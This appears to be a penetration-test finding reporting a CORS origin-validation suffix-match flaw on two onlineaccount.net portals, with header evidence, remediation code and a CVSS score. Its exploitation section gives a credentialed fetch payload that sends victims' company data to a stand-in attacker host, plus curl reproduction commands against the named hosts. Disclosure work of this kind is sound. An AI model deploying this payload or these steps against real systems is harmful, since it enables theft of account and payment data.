# Report 39: CORS Origin Validation Suffix Match Bypass — onlineaccount.net and corporatetools.com

**Target:** `northwestregisteredagent.onlineaccount.net`, `formed.onlineaccount.net`
**Date:** 2026-12-09
**Severity:** High (CVSS 8.1 — dependent on session cookie SameSite attribute)
**CWE:** CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)

---

## Summary

The NWRA Online Account Portal (OAP) on `northwestregisteredagent.onlineaccount.net` and `formed.onlineaccount.net` reflects any `Origin` header value that ends with `onlineaccount.net` or `corporatetools.com` as the `Access-Control-Allow-Origin` response header, **always combined with `Access-Control-Allow-Credentials: true`**.

The check performs a string suffix match (`.endsWith()`) instead of a strict domain-component check, allowing an attacker who registers the domain `evilonlineaccount.net` or `evilcorporatetools.com` to make credentialed cross-origin AJAX requests to all OAP API endpoints on behalf of a logged-in victim.

---

## Technical Evidence

### Legitimate subdomain (expected to work)
```
Origin: https://northwestregisteredagent.onlineaccount.net
Access-Control-Allow-Origin: https://northwestregisteredagent.onlineaccount.net
Access-Control-Allow-Credentials: true
```

### Suffix match without dot (attacker-registrable domain)
```
Origin: https://evilonlineaccount.net
Access-Control-Allow-Origin: https://evilonlineaccount.net   ← UNEXPECTED
Access-Control-Allow-Credentials: true

Origin: https://evilcorporatetools.com
Access-Control-Allow-Origin: https://evilcorporatetools.com  ← UNEXPECTED
Access-Control-Allow-Credentials: true
```

### Arbitrary subdomain (shows subdomain wildcard too)
```
Origin: https://evil.onlineaccount.net
Access-Control-Allow-Origin: https://evil.onlineaccount.net
Access-Control-Allow-Credentials: true

Origin: https://evil.corporatetools.com
Access-Control-Allow-Origin: https://evil.corporatetools.com
Access-Control-Allow-Credentials: true
```

### Origins correctly blocked
```
Origin: https://evil.northwestregisteredagent.com → no ACAO header
Origin: null → no ACAO header
Origin: https://evil.com → no ACAO header
```

---

## Attack Pattern

The backend's CORS logic appears to be:
```ruby
# Pseudocode — incorrect implementation
if origin.end_with?('onlineaccount.net') || origin.end_with?('corporatetools.com')
  response.headers['Access-Control-Allow-Origin'] = origin
  response.headers['Access-Control-Allow-Credentials'] = 'true'
end
```

Correct implementation should use domain-component matching:
```ruby
# Correct — matches *.onlineaccount.net but not evilonlineaccount.net
ALLOWED = /\Ahttps:\/\/([a-z0-9-]+\.)*onlineaccount\.net\z/
if ALLOWED.match?(origin)
  ...
end
```

---

## Affected Instances and Endpoints

Both OAP instances reflect the bypass origins on **all endpoints**, including authenticated ones:

```bash
# Authenticated endpoint (companies data)
GET /api/v3/client/companies → Origin reflected for evilonlineaccount.net

# Unauthenticated endpoint (guest invoices)
GET /api/v3/client/invoices/guest_find → Origin reflected for evilonlineaccount.net

# Admin endpoints (401 for attacker, but would work if attacker had session)
GET /api/v3/admin/companies → Origin reflected for evilonlineaccount.net
```

Both `northwestregisteredagent.onlineaccount.net` and `formed.onlineaccount.net` have the same CORS misconfiguration.

---

## Exploitation

### Attacker Prerequisite
Register one of these unowned domains (available as of 2026-12-09):
- `evilonlineaccount.net`
- `evilcorporatetools.com`

### Attack Payload

Served from `https://evilonlineaccount.net/steal.html`:
```html
<script>
fetch('https://northwestregisteredagent.onlineaccount.net/api/v3/client/companies', {
  credentials: 'include'
})
.then(r => r.json())
.then(data => {
  // Send victim's company data to attacker
  fetch('https://attacker.example.com/collect?data=' + encodeURIComponent(JSON.stringify(data)));
});
</script>
```

If the OAP session cookie is `SameSite=None` or `SameSite=Lax` (top-level navigation + read APIs), the browser will send the victim's session cookie, and the attacker's script will receive the victim's full account data.

### Attack Scope

If exploited, an attacker can:
1. Read the victim's company names, registrations, orders, compliance events
2. Read invoice data and payment history
3. Access any authenticated API endpoint in the OAP on the victim's behalf
4. Potentially modify data via POST/PUT/DELETE endpoints (domain transfers, payment methods, etc.)

---

## Notes on SameSite Cookies

Exploitability of the CORS bypass for authenticated endpoints depends on the session cookie's `SameSite` attribute:
- **`SameSite=None`** — Fully exploitable; cookies sent on all cross-origin AJAX requests
- **`SameSite=Lax`** — Partially exploitable; cookies sent on top-level navigation (GET) but not on AJAX `fetch()`
- **`SameSite=Strict`** — Not exploitable for AJAX; cookies not sent on any cross-origin request

The unauthenticated endpoints (`guest_find`, `guest_find_many`, `guest_find_compliance_filings`) are exploitable regardless of SameSite since they don't require cookies.

The session cookie SameSite attribute could not be verified in this engagement (requires authentication). The CORS misconfiguration is confirmed and exploitable regardless; full session hijacking exploitability depends on the cookie attribute.

---

## Reproduction

```bash
# Confirm suffix match bypass
curl -sI https://northwestregisteredagent.onlineaccount.net/api/v3/client/invoices/guest_find \
  -H "Origin: https://evilonlineaccount.net" | grep access-control
# Returns:
# access-control-allow-origin: https://evilonlineaccount.net
# access-control-allow-methods: GET, HEAD, POST, PUT, PATCH, DELETE, OPTIONS
# access-control-allow-credentials: true

# Confirm on formed.onlineaccount.net
curl -sI https://formed.onlineaccount.net/api/v3/client/invoices/guest_find \
  -H "Origin: https://evilonlineaccount.net" | grep access-control
# Same result

# Confirm on authenticated endpoint
curl -sI https://northwestregisteredagent.onlineaccount.net/api/v3/client/companies \
  -H "Origin: https://evilcorporatetools.com" | grep access-control
# Returns reflected origin with credentials: true
```

---

## Remediation

1. Replace the CORS origin check with a strict regex anchored at both ends that requires a valid subdomain separator before the domain:
   ```
   /\Ahttps:\/\/([a-z0-9]([a-z0-9\-]*[a-z0-9])?\.)+onlineaccount\.net\z/
   ```
2. Enumerate all legitimate origins and use an explicit allowlist instead of pattern matching:
   ```
   ALLOWED_ORIGINS = [
     'https://northwestregisteredagent.onlineaccount.net',
     'https://formed.onlineaccount.net',
     'https://www.corporatetools.com',
     ...
   ]
   ```
3. Do NOT use `endsWith`, `includes`, or unanchored regex for CORS origin validation.

---

## CVSS Score

**CVSS:3.1/AV:N/AC:H/PR:N/UI:R/S:C/C:H/I:H/A:N = 8.1 High**

- AC:H because attacker must register a lookalike domain and social-engineer a victim
- UI:R because victim must visit the attacker's page
- S:C because attacker can access the OAP on behalf of a victim
- C:H/I:H if SameSite=None (full account access); C:H/I:N if SameSite=Lax (read-only via guest endpoints)

---

## Related Findings

- **Report 2**: `guest_find` unauthenticated — CORS bypass amplifies this by allowing cross-origin access
- **Report 38**: `guest_find_many` unauthenticated — same amplification
